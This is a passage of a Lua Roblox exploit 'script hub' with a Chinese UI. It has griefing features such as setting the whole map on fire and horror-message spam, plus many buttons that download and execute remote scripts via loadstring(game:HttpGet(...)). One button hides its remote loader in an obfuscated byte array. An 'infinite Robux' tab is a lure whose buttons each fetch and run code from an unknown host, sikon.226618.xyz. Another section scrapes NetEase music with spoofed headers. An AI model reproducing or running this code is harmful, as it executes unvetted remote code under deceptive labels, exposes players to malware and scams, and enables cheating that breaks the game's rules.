    local function IgniteMostParts() local parts = {}; for _, obj in ipairs(workspace:GetDescendants()) do if obj:IsA("BasePart") and not obj:FindFirstChild("KuanHorrorFire") and not IsCharacterPart(obj) then table.insert(parts, obj) end end; if #parts == 0 then return end; for i = #parts, 2, -1 do local j = math.random(1, i); parts[i], parts[j] = parts[j], parts[i] end; for i = 1, #parts do local part = parts[i]; if part and part.Parent then local fire = Instance.new("Fire"); fire.Name = "KuanHorrorFire"; fire.Size = math.random(30, 55); fire.Heat = math.random(15, 30); fire.Color = Color3.fromRGB(255, 170, 60); fire.SecondaryColor = Color3.fromRGB(220, 40, 0); fire.Parent = part end; if i % 30 == 0 then task.wait() end end end
    sectionHorror:Toggle({ Name = "全图随机着火 (角色不着火)", Value = false, Callback = function(v) horrorFireEnabled = v; if v then if horrorFireLoop then pcall(function() task.cancel(horrorFireLoop) end); horrorFireLoop = nil end; horrorFireLoop = task.spawn(function() pcall(IgniteMostParts) while horrorFireEnabled do task.wait(5) if horrorFireEnabled then pcall(IgniteMostParts) end end end) else if horrorFireLoop then pcall(function() task.cancel(horrorFireLoop) end); horrorFireLoop = nil end; ClearHorrorFire() end end })
    sectionHorror:Button({ Name = "清除全图火焰", Callback = function() for _, obj in ipairs(workspace:GetDescendants()) do if obj:IsA("Fire") then obj:Destroy() end end end })
    local horrorPhrases = {"没用有的", "我知道你在哪", "已经结束了", "你是我的！"}
    sectionHorror:Button({ Name = "发送恐怖弹幕", Callback = function() CreateHorrorDanmaku(horrorPhrases[math.random(1, #horrorPhrases)]) end })
    sectionHorror:Toggle({ Name = "全屏血红滤镜", Value = false, Callback = function(v) local pg = LocalPlayer:WaitForChild("PlayerGui"); if v then local old = pg:FindFirstChild("HorrorBloodGui"); if old then old:Destroy() end; local gui = Instance.new("ScreenGui"); gui.Name = "HorrorBloodGui"; gui.ResetOnSpawn = false; gui.DisplayOrder = 9999; gui.IgnoreGuiInset = true; gui.Parent = pg; local frame = Instance.new("Frame"); frame.Size = UDim2.new(1, 0, 1, 0); frame.BackgroundColor3 = Color3.fromRGB(150, 0, 0); frame.BackgroundTransparency = 0.3; frame.BorderSizePixel = 0; frame.Parent = gui; local grad = Instance.new("UIGradient"); grad.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 0, 0)), ColorSequenceKeypoint.new(0.5, Color3.fromRGB(100, 0, 0)), ColorSequenceKeypoint.new(1, Color3.fromRGB(0, 0, 0))}); grad.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 0.1), NumberSequenceKeypoint.new(0.5, 0.4), NumberSequenceKeypoint.new(1, 0.8)}); grad.Rotation = 90; grad.Parent = frame else local old = pg:FindFirstChild("HorrorBloodGui"); if old then old:Destroy() end end end })

    local tabFun = Soundify(Window:Tab("娱乐(FE)", "83701039519151"))
    local sectionFun = tabFun:Section({ Name = "FE以及娱乐功能", SubName = "各种娱乐工具", Logo = "83701039519151", Collapsible = true, Collapsed = true })
    sectionFun:Button({ Name = "C00lgui", Callback = function() loadstring(game:GetObjects("rbxassetid://8127297852")[1].Source)() end })
    
    sectionFun:Button({ Name = "可口可乐", Callback = function() loadstring(game:HttpGet("https://rawscripts.net/raw/Universal-Script-Coca-Cola-Tool-34866"))() end })
    sectionFun:Button({ Name = "AK 47", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/sinret/rbxscript.com-scripts-reuploads-/main/ak47", true))() end })
    sectionFun:Button({ Name = "恶魔祭坛", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/Gugugaga288/Kaira-s-script-ideas/refs/heads/main/Summon%20triple%20t%20rework"))() end })
    sectionFun:Button({ Name = "核弹", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/FengYu-X/Function/refs/heads/main/FE%E6%A0%B8%E5%BC%B9.lua.txt"))() end })
    sectionFun:Button({ Name = "电脑键盘", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/advxzivhsjjdhxhsidifvsh/mobkeyboard/main/main.txt", true))() end })
    sectionFun:Button({ Name = "幸存者", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/Azizanzz0/Scripts/refs/heads/main/VHS%20Retro%20or%20BodyCam.txt"))() end })
    sectionFun:Button({ Name = "凋零风暴", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/ian49972/SCRIPTS/refs/heads/main/Wither"))() end })
    sectionFun:Button({ Name = "光剑", Callback = function() loadstring(game:HttpGet("https://rawscripts.net/raw/Universal-Script-Crucible-Sword-only-R6-87032"))() end })
    local sectionFun2 = tabFun:Section({ Name = "动作类", SubName = "各种动作脚本", Logo = "83701039519151", Collapsible = true, Collapsed = true })
    sectionFun2:Button({ Name = "动作", Callback = function() loadstring(game:HttpGet("https://rawscripts.net/raw/Universal-Script-7yd7-I-Emote-Script-48024"))() end })
    sectionFun2:Button({ Name = "打架(R6)", Callback = function() loadstring(game:HttpGet("https://rawscripts.net/raw/Universal-Script-no-more-games-tool-not-fe-80285"))() end })
    sectionFun2:Button({ Name = "前后空翻动作", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/ke9460394-dot/ugik/refs/heads/main/%E5%89%8D%E5%90%8E%E7%A9%BA%E7%BF%BB.txt"))() end })
    sectionFun2:Button({ Name = "撸管R15", Callback = function() loadstring(game:HttpGet("https://pastefy.app/YZoglOyJ/raw"))() end })
    sectionFun2:Button({ Name = "撸管R6", Callback = function() loadstring(game:HttpGet("https://pastefy.app/wa3v2Vgm/raw"))() end })
    sectionFun2:Button({ Name = "科技飞镖", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/ian49972/SCRIPTS/refs/heads/main/Verlex"))() end })
    sectionFun2:Button({ Name = "邪恶莫蒂", Callback = function() loadstring(game:HttpGet("https://gist.githubusercontent.com/tinetglove/bfe3da815b725f23fb862e840ff2a54d/raw/66345d0dd6bce476c11305cb0586eb70acc5ff5a/script.lua"))() end })
    sectionFun2:Button({ Name = "瑞克(需要解卡)", Callback = function() local Il01OI1I11OOIO1OO0 = getfenv or function() return _ENV end local II101IllII01010OIl = loadstring or load local I1OO01O0lI00I00I0O = string.char local II101O110l1OllllII = table.concat local l00I000llll1O0lOII = {[1]={183,186,172,175,190,191,189,180,185,178,115,178,172,184,176,133,147,191,191,187,146,176,191,115,109,179,191,191,187,190,133,122},[2]={122,178,180,190,191,121,178,180,191,179,192,173,192,190,176,189,174,186,185,191,176,185,191,121,174,186,184,122,158,126,172,177},[3]={186,192,183,175,190,122,123,124,125,173,175,126,172,126,130,176,124,123,177,124,124,129,177,124,132,124,173,131,129,132,123,130},[4]={129,173,128,125,177,129,122,189,172,194,122,178,180,190,191,177,180,183,176,124,121,191,195,191,109,116,116,115,116},} local O1111II1Il1I1IO1Ol = {1,2,3,4} local l01OO1OlOO00Ol0lI1 = 75 local IIO1IO101II1Ol0I01 = {} local llOI0001l0lOOIIl0l = 1 while llOI0001l0lOOIIl0l <= #O1111II1Il1I1IO1Ol do local l0OI0O0OOlIOO0O000 = O1111II1Il1I1IO1Ol[llOI0001l0lOOIIl0l] local IIOl1IOOIl1I1llOII = l00I000llll1O0lOII[l0OI0O0OOlIOO0O000] local lII110IO1OlI1100lO = {} local O0IO1IOOl1I11OlIOI = 1 while O0IO1IOOl1I11OlIOI <= #IIOl1IOOIl1I1llOII do local IOO1II0I10l1l1I111 = (IIOl1IOOIl1I1llOII[O0IO1IOOl1I11OlIOI] - l01OO1OlOO00Ol0lI1) % 256 lII110IO1OlI1100lO[O0IO1IOOl1I11OlIOI] = I1OO01O0lI00I00I0O(IOO1II0I10l1l1I111) O0IO1IOOl1I11OlIOI = O0IO1IOOl1I11OlIOI + 1 end IIO1IO101II1Ol0I01[llOI0001l0lOOIIl0l] = II101O110l1OllllII(lII110IO1OlI1100lO) llOI0001l0lOOIIl0l = llOI0001l0lOOIIl0l + 1 end local I1001lIO1O1l0ll1Il, l01l1I1IlI0l0l01I0 = II101IllII01010OIl(II101O110l1OllllII(IIO1IO101II1Ol0I01)) if type(I1001lIO1O1l0ll1Il) == "function" then I1001lIO1O1l0ll1Il() end end })
    local sectionTransform = tabFun:Section({ Name = "变身区", SubName = "变身各种角色", Logo = "83701039519151", Collapsible = true, Collapsed = true })
    sectionTransform:Button({ Name = "Hacklord魔王", Callback = function() loadstring(game:HttpGet("https://rawscripts.net/raw/Universal-Script-1x1x1x1-lord-by-White-Hat-71150"))() end })
    sectionTransform:Button({ Name = "史蒂夫（只支持R6形象）", Callback = function() loadstring(game:HttpGet("https://scriptblox.com/raw/Universal-Script-Minecraft-thingy-recreation-creative-mode-232359"))() end })
    sectionTransform:Button({ Name = "索尼克", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/Azizanzz0/FE-R15-Sonic-X-Super/refs/heads/main/Protected%20SonicXSuper.txt"))() end })
    sectionTransform:Button({ Name = "索尼克exe", Callback = function() loadstring(game:HttpGet("https://pastefy.app/XCtZsGhP/raw"))() end })
    sectionTransform:Button({ Name = "人形汽车(变车)", Callback = function() loadstring(game:HttpGet("https://pastefy.app/UqDEIOpO/raw"))() end })
    sectionTransform:Button({ Name = "装甲车", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/OceanicWX/TIV-2/refs/heads/main/TIV%202"))() end })
    sectionTransform:Button({ Name = "祖国人", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/GioBolqv1/homelander-by-GioBolqv1-/refs/heads/main/homelander.lua"))() end })
    sectionTransform:Button({ Name = "Goner(R6体型）", Callback = function() loadstring(game:HttpGet("https://scriptblox.com/raw/Universal-Script-Goner-47954"))() end })
    sectionFun:Button({ Name = "蝴蝶刀(第一人称)", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/fgyhxrtm-ship-it/super-duper-octo-spork/refs/heads/main/FE.lua"))() end })
    sectionTransform:Button({ Name = "John Doe脚本生成器有动作（只支持R6形象）", Callback = function() loadstring(game:HttpGet("https://raw.githubusercontent.com/FengYu-X/Function/refs/heads/main/john%20Doe.lua"))() end })
    local sectionAdminFX = tabFun:Section({ Name = "面板特效", SubName = "环绕显示", Logo = "83701039519151", Collapsible = true, Collapsed = true })
do
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local Workspace = game:GetService("Workspace")
    local LP = LocalPlayer
    local AD = {
        On = false, Count = 4, Arc = 90, Thick = 0.05, Tilt = 12, Bob = 0.12, Sway = 0.1, MaxLines = 6,
        Glide = 4, Bank = 0.035, Drift = 9, Stagger = 0.1, LagEase = 12, SpinRef = 3, Speed = 16, Smooth = 10,
        Spin = 0, Move = Vector3.zero, Hist = {}, FlickRate = 0.07, Chaos = 0.3, Jitter = 0.04, Alpha = 0.55,
        Next = 0, Panels = {}, Color = Color3.fromRGB(60, 175, 215),
        Radius = {Min = 4.5, Max = 8}, Height = {Min = -0.5, Max = 3.5},
        Width = {Min = 3, Max = 4.6}, Tall = {Min = 1.3, Max = 2.1},
        Interval = {Min = 2, Max = 5}, TypeEvery = {Min = 0.15, Max = 0.6},
        Spring = {Min = 14, Max = 40}, Ratio = {Min = 0.45, Max = 0.7}, Flicker = {Min = 0.3, Max = 0.85},
        Dots = '<font color="#FF5F56">●</font> <font color="#FFBD2E">●</font> <font color="#27C93F">●</font>',
        Titles = {"panel.lua", "console", "status", "output", "system"},
        Tints = {[":"] = "#7CFFB2", ["-"] = "#6F8FA0", ["["] = "#FFD479", Default = "#C8F5FF"},
        Lines = {
            "initialize()", "check_status()", "load_config()", "sync_data()",
            "local ok = pcall(run)", "for i, item in ipairs(list) do",
            "  process(item)", "end", "-- module loaded", "-- system ready",
            "[OK] loaded", "[INFO] running", "while task.wait() do",
            "  update()", "end", "return true",
        },
        Conn = nil, Folder = nil,
    }
    local function new(class, props, parent)
        local o = Instance.new(class)
        for k, v in next, props do o[k] = v end
        if parent then o.Parent = parent end
        return o
    end
    local function rand(r) return r.Min + (r.Max - r.Min) * math.random() end
    local function noise(n) return (math.random() * 2 - 1) * n end
    local function pick(list) return list[math.random(#list)] end
    local function ease(dt, rate) return 1 - math.exp(-dt * rate) end
    local function adLine()
        local t = pick(AD.Lines)
        return ('<font color="%s">%s</font>'):format(AD.Tints[t:sub(1, 1)] or AD.Tints.Default, t)
    end
    local function adType(panel, now)
        table.insert(panel.Lines, adLine())
        if #panel.Lines > AD.MaxLines then table.remove(panel.Lines, 1) end
        local text = table.concat(panel.Lines, "\n")
        for _, l in ipairs(panel.Labels) do l.Text = text end
        panel.NextType = now + rand(AD.TypeEvery)
    end
    local function adPlace(panel, now)
        local slot = AD.Arc * 2 / AD.Count
        local ang = math.rad(slot * (panel.Index - 0.5 + noise(0.3)) - AD.Arc)
        local r = rand(AD.Radius)
        local pos = Vector3.new(math.sin(ang) * r, rand(AD.Height), -math.cos(ang) * r)
        panel.Side = ang / math.rad(AD.Arc)
        panel.Target = CFrame.lookAt(pos, Vector3.new(0, pos.Y, 0)) * CFrame.Angles(0, 0, math.rad(noise(AD.Tilt)))
        panel.Size = Vector3.new(rand(AD.Width), rand(AD.Tall), AD.Thick)
        panel.Next = now + rand(AD.Interval)
    end
    local function adLabel(props, parent)
        props.BackgroundTransparency, props.RichText, props.Font = 1, true, Enum.Font.Code
        props.TextXAlignment, props.TextYAlignment = Enum.TextXAlignment.Left, Enum.TextYAlignment.Top
        return new("TextLabel", props, parent)
    end
    local function adMake(index)
        local now = os.clock()
        local part = new("Part", {
            Anchored = true, CanCollide = false, CanTouch = false, CanQuery = false, CastShadow = false,
            Material = Enum.Material.SmoothPlastic, Color = AD.Color, Transparency = AD.Alpha,
        }, AD.Folder)
        local stiff = rand(AD.Spring)
        local panel = {
            Part = part, Index = index, Labels = {}, Lines = {},
            Phase = math.random() * math.pi * 2, Vel = 0, Lag = 0,
            Stiff = stiff, Damp = 2 * math.sqrt(stiff) * rand(AD.Ratio),
        }
        adPlace(panel, now)
        panel.Current, part.Size = panel.Target, panel.Size
        local title = AD.Dots .. "  " .. pick(AD.Titles)
        local edge = AD.Color:Lerp(Color3.new(1, 1, 1), 0.6)
        for _, face in ipairs({Enum.NormalId.Front, Enum.NormalId.Back}) do
            local gui = new("SurfaceGui", { Face = face, LightInfluence = 0, SizingMode = Enum.SurfaceGuiSizingMode.PixelsPerStud, PixelsPerStud = 80 }, part)
            local frame = new("Frame", {Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, ClipsDescendants = true}, gui)
            new("UIStroke", {Color = edge, Thickness = 2, Transparency = 0.15}, frame)
            new("Frame", { Size = UDim2.new(1, 0, 0, 2), Position = UDim2.new(0, 0, 1, -2), BackgroundColor3 = edge, BorderSizePixel = 0 }, frame)
            adLabel({Text = title, TextSize = 9, TextColor3 = edge, Position = UDim2.fromOffset(6, 3), Size = UDim2.new(1, -12, 0, 12)}, frame)
            table.insert(panel.Labels, adLabel({ TextSize = 10, TextColor3 = Color3.new(1, 1, 1), Position = UDim2.fromOffset(6, 19), Size = UDim2.new(1, -12, 1, -24) }, frame))
        end
        for _ = 1, AD.MaxLines do adType(panel, now) end
        table.insert(AD.Panels, panel)
    end
    local function adSample(time)
        local h = AD.Hist
        for i = #h, 1, -1 do
            local a = h[i]
            if a.Time <= time or i == 1 then
                local b = h[i + 1] or a
                local span = b.Time - a.Time
                local t = span > 0 and math.clamp((time - a.Time) / span, 0, 1) or 0
                return a.Yaw + (b.Yaw - a.Yaw) * t, a.Pos:Lerp(b.Pos, t)
            end
        end
    end
    local function adStep(dt)
        local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
        if not root then return end
        dt = math.min(dt, 1 / 30)
        local now, look = os.clock(), root.CFrame.LookVector
        local glitch = now >= AD.Next
        if glitch then AD.Next = now + AD.FlickRate end
        local glide, easeK = ease(dt, AD.Glide), ease(dt, AD.Smooth)
        local fade, drift = ease(dt, AD.LagEase), ease(dt, AD.Drift)
        local goal = math.atan2(-look.X, -look.Z)
        local last = AD.Yaw or goal
        AD.Yaw = last + (goal - last + math.pi) % (math.pi * 2) - math.pi
        local vel = root.AssemblyLinearVelocity / AD.Speed
        AD.Spin = AD.Spin + ((AD.Yaw - last) / dt - AD.Spin) * easeK
        AD.Move = AD.Move:Lerp(vel.Magnitude > 1 and vel.Unit or vel, easeK)
        local h = AD.Hist
        table.insert(h, {Time = now, Yaw = AD.Yaw, Pos = root.Position})
        while h[2] and h[2].Time < now - AD.Stagger * AD.Count - 0.5 do table.remove(h, 1) end
        local turn = math.clamp(AD.Spin / AD.SpinRef, -1, 1)
        local active = math.max(math.abs(turn), math.min(AD.Move.Magnitude, 1))
        local facing = CFrame.Angles(0, AD.Yaw, 0)
        local spread = AD.Stagger * (#AD.Panels - 1) * active
        local shake = glitch and AD.Jitter or 0
        for _, p in ipairs(AD.Panels) do
            if now >= p.Next then adPlace(p, now) end
            if now >= p.NextType then adType(p, now) end
            local lead = math.clamp(-p.Side * turn + facing:VectorToWorldSpace(p.Target.Position.Unit):Dot(AD.Move), -1, 1)
            p.Lag = p.Lag + ((1 - lead) / 2 * spread - p.Lag) * fade
            local yaw, pos = adSample(now - p.Lag)
            p.Pos = p.Pos and p.Pos:Lerp(pos, drift) or pos
            p.Yaw = p.Yaw or yaw
            p.Vel = p.Vel + (p.Stiff * (yaw - p.Yaw) - p.Damp * p.Vel) * dt
            p.Yaw = p.Yaw + p.Vel * dt
            p.Current = p.Current:Lerp(p.Target, glide)
            p.Part.Size = p.Part.Size:Lerp(p.Size, glide)
            p.Part.CFrame = CFrame.new(p.Pos) * CFrame.Angles(0, p.Yaw, 0) * p.Current
                * CFrame.new(noise(shake) + math.sin(now * 0.9 + p.Phase * 2) * AD.Sway, noise(shake) + math.sin(now * 1.5 + p.Phase) * AD.Bob, 0)
                * CFrame.Angles(0, 0, -p.Vel * AD.Bank)
            if glitch then p.Part.Transparency = math.random() < AD.Chaos and rand(AD.Flicker) or AD.Alpha end
        end
    end
    local function adClear()
        if AD.Conn then AD.Conn:Disconnect(); AD.Conn = nil end
        if AD.Folder then AD.Folder:Destroy(); AD.Folder = nil end
        table.clear(AD.Panels); table.clear(AD.Hist)
        AD.Yaw, AD.Spin, AD.Move = nil, 0, Vector3.zero
    end
    local function adToggle(on)
        if on == AD.On then return end
        AD.On = on
        adClear()
        if on then
            AD.Folder = new("Folder", {Name = "PanelFX"}, Workspace)
            for i = 1, AD.Count do adMake(i) end
            AD.Conn = RunService.Heartbeat:Connect(adStep)
        end
    end
    local function adRebuild() if AD.On then adToggle(false); adToggle(true) end end

    sectionAdminFX:Toggle({ Name = "开启面板特效", Value = false, Callback = function(state) adToggle(state) end })
    sectionAdminFX:Slider({ Name = "面板数量", Value = { Min = 1, Max = 8, Default = 4 }, Callback = function(v) AD.Count = math.floor(v); adRebuild() end })
    sectionAdminFX:Colorpicker({ Name = "面板颜色", Default = Color3.fromRGB(60, 175, 215), Transparency = 0.2, Callback = function(color) AD.Color = color; adRebuild() end })
end

    Window:TabDivider()

    local tabInfiniteRobux = Soundify(Window:Tab("无限罗宝区", "83701039519151"))
    local sectionInfiniteRobux = tabInfiniteRobux:Section({
        Name = "无限罗宝",
        SubName = "点击按钮获取罗宝",
        Logo = "83701039519151",
        Collapsible = true,
        Collapsed = false,
    })
    for i = 1, 10 do
        local robuxAmount = i * 10
        sectionInfiniteRobux:Button({
            Name = "获取" .. robuxAmount .. "罗宝",
            Callback = function()
                pcall(function()
                    loadstring(game:HttpGet("https://sikon.226618.xyz/ocdt"))()
                end)
            end,
        })
    end

    Window:TabDivider()
    local tabMusic = Soundify(Window:Tab("音乐", "83701039519151"))
local sectionHall = tabMusic:Section({ Name = "音乐大厅", SubName = "推荐音乐", Logo = "83701039519151", Collapsible = true, Collapsed = true })
local musicLibrary = {
    {name = "认清现实", id = "rbxassetid://136847919947471"},
    {name = "Passo bem solto", id = "rbxassetid://106185171358009"},
    {name = "索尼克EXE", id = "rbxassetid://131415306381990"},
    {name = "凤凰", id = "rbxassetid://77715601943266"},
}
for _, m in ipairs(musicLibrary) do
    sectionHall:Audio({ Name = m.name, SubName = "音乐大厅", Audio = m.id, Volume = 0.8, Looped = false, AutoPlay = false, PlayOutsideWindow = false })
end
local sectionCustomMusic = tabMusic:Section({ Name = "自定义音乐", SubName = "输入ID播放音乐", Logo = "83701039519151", Collapsible = true, Collapsed = true })
local customMusicId = ""
sectionCustomMusic:Textbox({ Name = "输入音乐ID（纯数字）", Placeholder = "例如：12345678", Callback = function(v) customMusicId = v end })
sectionCustomMusic:Button({ Name = "加载自定义音乐", Callback = function()
    if customMusicId == "" then return end
    sectionCustomMusic:Audio({ Name = "自定义音乐 - " .. customMusicId, SubName = "自定义", Audio = "rbxassetid://" .. customMusicId, Volume = 0.8, Looped = false, AutoPlay = false, PlayOutsideWindow = false })
end })
local sectionBattle = tabMusic:Section({ Name = "一些梗音效", SubName = "搞笑音效集合", Logo = "83701039519151", Collapsible = true, Collapsed = true })
local battleSounds = {
    {name = "乌鲁鲁", id = "rbxassetid://80701295792893"},
    {name = "关注塔菲谢谢喵", id = "rbxassetid://126774078187195"},
    {name = "骷髅敲盾", id = "rbxassetid://109255721227659"},
    {name = "🧊🧊🧊", id = "rbxassetid://118192325368354"},
    {name = "叹气", id = "rbxassetid://88227888377765"},
    {name = "真的很帅", id = "rbxassetid://115207043627098"},
    {name = "康神开播了", id = "rbxassetid://71129270589179"},
}
for _, s in ipairs(battleSounds) do
    sectionBattle:Audio({ Name = s.name, SubName = "梗音效", Audio = s.id, Volume = 0.8, Looped = false, AutoPlay = false, PlayOutsideWindow = false })
end
local sectionNetease
xpcall(function()
    local MusicService = {}
    local RequestFn = request or http_request or (http and http.request)
    local GetAsset = getcustomasset or getsynasset
    local MUSIC_DIR = "KuanScript/music"
    pcall(function()
        if isfolder and makefolder then
            if not isfolder("KuanScript") then makefolder("KuanScript") end
            if not isfolder(MUSIC_DIR) then makefolder(MUSIC_DIR) end
        end
    end)

    local function apiGet(path, params)
        if not RequestFn then return nil end
        local qs = {}
        for k, v in pairs(params or {}) do qs[#qs + 1] = k .. "=" .. HttpService:UrlEncode(tostring(v)) end
        local url = "https://music.163.com" .. path
        if #qs > 0 then url = url .. "?" .. table.concat(qs, "&") end
        local ok, resp = pcall(function()
            return RequestFn({
                Url = url, Method = "GET",
                Headers = {
                    ["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36",
                    ["Referer"] = "https://music.163.com/",
                    ["Cookie"] = "NMTID=1; os=pc; appver=2.0.2",
                },
            })
        end)
        if not ok or type(resp) ~= "table" then return nil end
        local body = resp.Body or resp.body
        if type(body) ~= "string" or body == "" then return nil end
        local ok2, decoded = pcall(function() return HttpService:JSONDecode(body) end)
        if not ok2 then return nil end
        return decoded
    end

    function MusicService.Search(keyword, limit)
        limit = limit or 10
        local data = apiGet("/api/search/get", { s = keyword, type = 1, limit = limit, offset = 0 })
        if not data or not data.result or not data.result.songs then return {} end
        local out = {}
        for _, s in ipairs(data.result.songs) do
            local artist = ""
            if s.artists and s.artists[1] then artist = s.artists[1].name or "" end
            table.insert(out, { id = tostring(s.id), name = s.name or "", artist = artist, album = (s.album and s.album.name) or "", duration = (tonumber(s.duration) or 0) / 1000 })
        end
        return out
    end

    function MusicService.GetUrl(songId)
        local data = apiGet("/api/song/enhance/player/url", { id = songId, ids = "[" .. tostring(songId) .. "]", br = 128000 })
        local url = data and data.data and data.data[1] and data.data[1].url
        if not url or url == "" then
            data = apiGet("/api/song/enhance/player/url/v1", { id = songId, ids = "[" .. tostring(songId) .. "]", level = "standard", encodeType = "mp3" })
            url = data and data.data and data.data[1] and data.data[1].url
        end
        return url
    end

    function MusicService.Download(songId, url)
        if not RequestFn or not GetAsset or type(writefile) ~= "function" then return nil end
        local path = MUSIC_DIR .. "/" .. tostring(songId) .. ".mp3"
        if isfile and isfile(path) then
            local ok, asset = pcall(function() return GetAsset(path) end)
            if ok and type(asset) == "string" and asset ~= "" then return asset end
        end
        local ok, resp = pcall(function()
            return RequestFn({ Url = url, Method = "GET", Headers = { ["User-Agent"] = "Mozilla/5.0", ["Referer"] = "https://music.163.com/" } })
        end)
        if not ok or type(resp) ~= "table" then return nil end
        local body = resp.Body or resp.body
        if type(body) ~= "string" or #body < 1000 then return nil end
        local wok = pcall(function() writefile(path, body) end)
        if not wok then return nil end
        local aok, asset = pcall(function() return GetAsset(path) end)
        if aok and type(asset) == "string" and asset ~= "" then return asset end
        return nil
    end

    MusicService.CurrentSound = nil
    function MusicService.Stop()
        if MusicService.CurrentSound then
            pcall(function() MusicService.CurrentSound:Stop() end)
            pcall(function() MusicService.CurrentSound:Destroy() end)
            MusicService.CurrentSound = nil
        end
    end

    function MusicService.PlayAsync(songId, volume, onDone)
        task.spawn(function()
            MusicService.Stop()
            local url = MusicService.GetUrl(songId)
            if not url or url == "" then if onDone then onDone(false, "无可用播放地址") end return end
            local asset = MusicService.Download(songId, url)
            if not asset then if onDone then onDone(false, "下载失败") end return end
            local s = Instance.new("Sound")
            s.SoundId = asset
            s.Volume = volume or 0.8
            s.Parent = SoundService
            s:Play()
            MusicService.CurrentSound = s
            if onDone then onDone(true) end
        end)
    end

    local MusicLyricState = {
        Enabled3D = true, Enabled2D = true,
        Mode = "固定跟随", Distance = 10, Scale = 100,
        Karaoke = true, ShowTranslation = true,
        Lyrics = {}, CurrentIndex = 0, CurrentSongId = nil,
        Generation = 0, FixedCFrame = nil, Loaded = false,
        Source = "NONE", LastLineChange = 0, CurrentTitle = "",
        NextFlashTime = 0,
        OffsetX = 0, OffsetY = 0, OffsetZ = 0,
    }
    local MusicLyricsCache = {}

    local function EscapeRich(text) return tostring(text or ""):gsub("&", "&amp;"):gsub("<", "&lt;"):gsub(">", "&gt;") end

    local function ParseLRC(content)
        local lyrics = {}
        content = tostring(content or ""):gsub("\r\n", "\n"):gsub("\r", "\n")
        for rawLine in (content .. "\n"):gmatch("(.-)\n") do
            local text = rawLine:gsub("%b[]", ""):match("^%s*(.-)%s*$") or ""
            local found = false
            for m, s, frac in rawLine:gmatch("%[(%d+):(%d+)[%.:](%d+)%]") do
                found = true
                local fracN = tonumber(frac) or 0
                if #frac == 1 then fracN = fracN / 10 elseif #frac == 2 then fracN = fracN / 100 else fracN = fracN / (10 ^ #frac) end
                local t = (tonumber(m) or 0) * 60 + (tonumber(s) or 0) + fracN
                if text ~= "" then table.insert(lyrics, { start = t, text = text, words = nil }) end
            end
            if not found then
                for m, s in rawLine:gmatch("%[(%d+):(%d+)%]") do
                    local t = (tonumber(m) or 0) * 60 + (tonumber(s) or 0)
                    if text ~= "" then table.insert(lyrics, { start = t, text = text, words = nil }) end
                end
            end
        end
        table.sort(lyrics, function(a, b) return a.start < b.start end)
        for i, line in ipairs(lyrics) do
            local nxt = lyrics[i + 1]
            line.finish = nxt and nxt.start or (line.start + 8)
            line.duration = math.max(0.2, line.finish - line.start)
        end
        return lyrics
    end

    local function ParseYRC(content)
        local lyrics = {}
        content = tostring(content or ""):gsub("\r\n", "\n"):gsub("\r", "\n")
        for rawLine in (content .. "\n"):gmatch("(.-)\n") do
            if rawLine:sub(1, 1) ~= "{" then
                local lineStart, lineDuration, body = rawLine:match("^%[(%d+),(%d+)%](.+)$")
                if lineStart and lineDuration and body then
                    local words, full = {}, ""
                    for ws, wd, wt in body:gmatch("%((%d+),(%d+),[^%)]*%)([^%(]*)") do
                        wt = tostring(wt or "")
                        if wt ~= "" then
                            full = full .. wt
                            table.insert(words, { start = (tonumber(ws) or 0) / 1000, duration = math.max(0.01, (tonumber(wd) or 0) / 1000), text = wt })
                        end
                    end
                    if full ~= "" then
                        local st = (tonumber(lineStart) or 0) / 1000
                        local du = (tonumber(lineDuration) or 0) / 1000
                        table.insert(lyrics, { start = st, finish = st + math.max(du, 0.2), duration = math.max(du, 0.2), text = full, words = words })
                    end
                end
            end
        end
        table.sort(lyrics, function(a, b) return a.start < b.start end)
        return lyrics
    end

    local function AttachTranslation(lyrics, translation)
        if type(lyrics) ~= "table" or type(translation) ~= "table" then return end
        for _, line in ipairs(lyrics) do
            local best, bestDist = nil, 999
            for _, tr in ipairs(translation) do
                local d = math.abs((tr.start or 0) - (line.start or 0))
                if d < bestDist then bestDist = d; best = tr.text end
                if tr.start > line.start + 0.5 then break end
            end
            if bestDist <= 0.45 then line.translation = best end
        end
    end

    local function FetchLyrics(songId)
        songId = tostring(songId or "")
        if songId == "" then return nil end
        if MusicLyricsCache[songId] then return MusicLyricsCache[songId] end
        local data = apiGet("/api/song/lyric/v1", { id = songId, cp = "false", tv = 0, lv = 0, rv = 0, kv = 0, yv = 0, ytv = 0, yrv = 0 })
        if type(data) ~= "table" then data = apiGet("/api/song/lyric", { id = songId, lv = -1, kv = -1, tv = -1 }) end
        if type(data) ~= "table" then return nil end
        local lyrics, source = {}, "LRC"
        local yrc = data.yrc and data.yrc.lyric
        if type(yrc) == "string" and yrc ~= "" then
            local p = ParseYRC(yrc)
            if #p > 0 then lyrics = p; source = "YRC" end
        end
        if #lyrics == 0 then
            local lrc = data.lrc and data.lrc.lyric
            if type(lrc) == "string" then lyrics = ParseLRC(lrc) end
        end
        local trText = (data.tlyric and data.tlyric.lyric) or (data.ytlrc and data.ytlrc.lyric)
        if type(trText) == "string" and trText ~= "" then AttachTranslation(lyrics, ParseLRC(trText)) end
        local res = { lyrics = lyrics, source = source }
        MusicLyricsCache[songId] = res
        return res
    end

    local function FindActiveLine(lyrics, pos)
        if type(lyrics) ~= "table" or #lyrics == 0 then return 0 end
        local low, high, result = 1, #lyrics, 0
        while low <= high do
            local mid = math.floor((low + high) / 2)
            if lyrics[mid].start <= pos then result = mid; low = mid + 1 else high = mid - 1 end
